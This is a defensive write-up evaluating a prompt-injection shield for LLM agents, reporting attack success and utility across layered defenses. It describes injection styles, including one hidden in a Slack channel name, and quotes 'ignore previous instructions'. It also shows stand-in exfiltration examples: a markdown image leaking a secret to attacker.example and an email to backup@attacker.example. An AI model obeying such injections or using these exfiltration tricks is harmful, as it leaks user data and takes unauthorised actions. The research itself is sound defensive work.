# Defense-in-depth against indirect prompt injection: what actually moves ASR?

*InjectionShield 1.0.0, December 2026. Every number comes from the
committed results in `eval/results/` or the live reruns documented in
[Evaluation](../evaluation.md).*

An agent that reads email, web pages or shared documents takes orders from
whoever wrote them. That is indirect prompt injection, and it sits at the
top of the OWASP Top 10 for LLM applications for a reason: the attacker
never talks to the model, they only need to put text where the agent will
read it.

I built **InjectionShield**, an OpenAI-compatible proxy
that sits between an agent and its model, and measured every layer against
public benchmarks: AgentDojo, garak, PyRIT and a custom suite of 240
indirect injections hidden in emails, HTML, PDFs and JSON. The question I
wanted answered was not "can I build a detector" but "which defenses
actually lower the attack success rate (ASR), and what do they cost?"

Short answer: detection helps less than you would hope, controlling what
the agent is allowed to *do* with untrusted data helps more, and the price
is paid in utility.

## The setup

The proxy applies four layers:

1. **Detection on input** (L1 for user messages, L2 for tool output): 57
   YARA-style signatures over normalised text (Unicode folding, zero-width
   and tag characters stripped, base64 and escape sequences decoded) and a
   fine-tuned DeBERTa-v3-small classifier exported to int8 ONNX.
2. **Spotlighting**: untrusted tool output is marked before the model sees
   it, by delimiting, datamarking (a marker between words) or base64
   encoding, following Microsoft's spotlighting paper.
3. **Tool-call policy** (L3): a per-session record of untrusted content;
   a tool call to a sink (send email, transfer money, run a shell, post a
   message) is blocked or paused for confirmation when its destination or
   arguments came from that content.
4. **Output guard** (L4): links and images to unlisted domains, secrets and
   personal data are removed from answers, and answers that repeat the
   system prompt are caught.

Everything ran locally: `qwen3:8b` on Ollama with thinking off, AgentDojo
v1.2.2 over all four suites (97 user tasks, 949 attacked runs per arm).

## Result 1: the shield cuts attack success by three quarters

| | Without shield | With shield |
|---|---|---|
| AgentDojo targeted ASR | 13.0% | 2.95% |
| Custom suite ASR, end to end | 33.8% | 5.4% |
| PyRIT multi-turn attacks on a demo agent | 18.5% | 0% |
| garak mean failure rate (probes with a failure) | 51.5% | 7.6% |

That meets the goal I set at the start (at least a 70% relative reduction).
It is not zero, and I do not expect it to reach zero.

## Result 2: most of that came from the tool-call policy, not detection

The most useful experiment was a replay. I logged every undefended
AgentDojo run, then replayed the model's exact replies through the proxy
with a scripted upstream, so the only thing that changed was the shield.

On input, the shield did not flag AgentDojo's injection texts in a way
that changed what the model saw. Its `important_instructions` attack is a
polite paragraph addressed to the assistant, in the voice of the user,
with no "ignore previous instructions" in sight. Every attack the shield stopped in that replay was
stopped at the tool call or in the answer.

My own custom suite tells the same story from the other side. Detection
caught 75% of attacks overall, but only **25%** of the "continuation" and
"subtle" styles, where the injection reads like the rest of the document.
Those are exactly the styles a careful attacker uses.

The tool-call policy does not care how persuasive the text was. If the
model tries to email `backup@attacker.example` and that address only ever
appeared in a fetched page, the call stops:

```text
TOOL-TAINT-DEST recipient "backup@attacker.example" in argument "to" of
send_email comes from untrusted content (tool:read_inbox)
```

## Result 3: spotlighting helps, encoding helps too much

On a seeded AgentDojo subset, I compared spotlighting modes:

| Mode | Targeted ASR | Utility |
|---|---|---|
| none | 20.6% | 40.0% |
| provenance notice in the system prompt | 21.9% | 40.0% |
| delimiting with random boundaries | 22.5% | 37.5% |
| **datamarking** | **12.5%** | **40.0%** |
| base64 encoding | 0% | 22.5% |

Telling the model "this is untrusted" did nothing. Wrapping it in
delimiters did nothing. Interleaving a marker character between the words
of untrusted text cut ASR by 40% for free, so it became the default.
Encoding stopped every attack, but an 8B model cannot do its job on base64
either, and utility halved.

## Result 4: the output guard is cheap and decisive for one attack class

Markdown-image exfiltration (`![x](https://attacker.example/?q=<secret>)`)
succeeded in **100%** of custom-suite runs without the shield and **0%**
with it. garak's markdown exfiltration probes went from 58% to 100% passed.
After the M6 evaluation showed that plain attacker links still got
through, links to unlisted domains are kept only if the user named them or
they were quoted from the conversation; PyRIT attack success through the
shield then fell from 18.5% to 0%.

## Result 5: adaptive attackers find the gaps in signatures

I attacked my own detectors with paraphrases, instructions split across
documents, seven languages and Unicode tricks, wrote new signatures from
the misses in a *dev* half, and measured a *holdout* half I had not looked
at. Detection on dev went from 43% to 95%. On holdout it went from 49% to
57%. New signatures generalise to the attacks you wrote them for, and only
a little beyond. That is the strongest argument I have for not relying on
detection alone.

## The cost: utility

| | Without shield | With shield |
|---|---|---|
| AgentDojo utility, no attack | 36.1% | 22.7% |

The shield keeps 63% of undefended utility; my target was 90%. Reading the
failed runs, most losses are legitimate tasks that look like attacks to an
information-flow policy: "pay the bill in this file" (the IBAN comes from
a tool output), "send it to the address on her website" (the recipient
comes from a web page). A confirmation prompt is the right answer for a
human-facing agent, but an unattended benchmark cannot click "yes".

I tried to close the gap without loosening a rule. A tool registry that
tells the shield which tools only read data removed a quarter of the
benign pauses in a replay, but recovered no task: the pauses it removed
were not the ones failing the tasks. The opt-in `unattended` policy, which
blocks instead of pausing and lets copied text through, keeps 80%, at
5.2% ASR instead of 4.1%.

The most instructive failure was my own. Slack's channel list looked like
safe, first-party data, so I let the registry mark it as trusted. Utility
rose to 86%, and so did attack success: AgentDojo's Slack workspace has a
channel whose *name* is the injection. Thirteen more attacks got through
before the replay caught it. "Trusted" data is only as trusted as the least
trusted person who can write to it.

So the 90% target is recorded as not met. Every task still lost sends
money, an invitation or an email to a destination read from a file, an
email or a web page, which is exactly where the attacker plants theirs.
Telling those apart needs a person, or a policy that knows the user's
intent better than a flow tracker can.

AgentDojo's own baselines show the same trade-off. Its `tool_filter`
reached 3.1% ASR at 20% utility, and a transformer injection detector
reached 1.9% at 15%, on the same subset where the shield scored 8.1% at
17.5% (before the ADR 0019 changes).

## Latency

The full shield, including the classifier, adds 65 ms at p95 per request
on a laptop CPU; without the classifier it adds 3.5 ms. The classifier is
the only layer that matters for latency, at about 69 ms per 512-token
window.

## What I would tell someone building an agent

1. **Constrain actions on untrusted data first.** Track where every
   destination and identifier came from, and make sinks (email, payments,
   shell, outbound HTTP) require either an allow-list or a human.
2. **Strip exfiltration channels from output.** It is cheap and it closes
   the most reliable exfiltration trick outright.
3. **Datamark untrusted content.** It is free and it helped.
4. **Treat detectors as telemetry, not a wall.** They catch the loud
   attacks and give you a log to hunt in; they will miss quiet ones.
5. **Measure utility as seriously as ASR.** A defense that blocks the
   user's own task will be turned off.

The code, results and every number in this post are in the
[repository](https://github.com/pratikjeware/injection-shield), with the
scripts to reproduce them. Version 1.0.0 is on the
[releases page](https://github.com/pratikjeware/injection-shield/releases/tag/v1.0.0);
`pip install "injection-shield[dashboard] @ git+https://github.com/pratikjeware/injection-shield.git@v1.0.0"`
and `injection-shield serve` put it in front of any OpenAI-compatible model. Prompt injection is not solved; the
honest goal is to make attacks expensive, visible and mostly harmless.
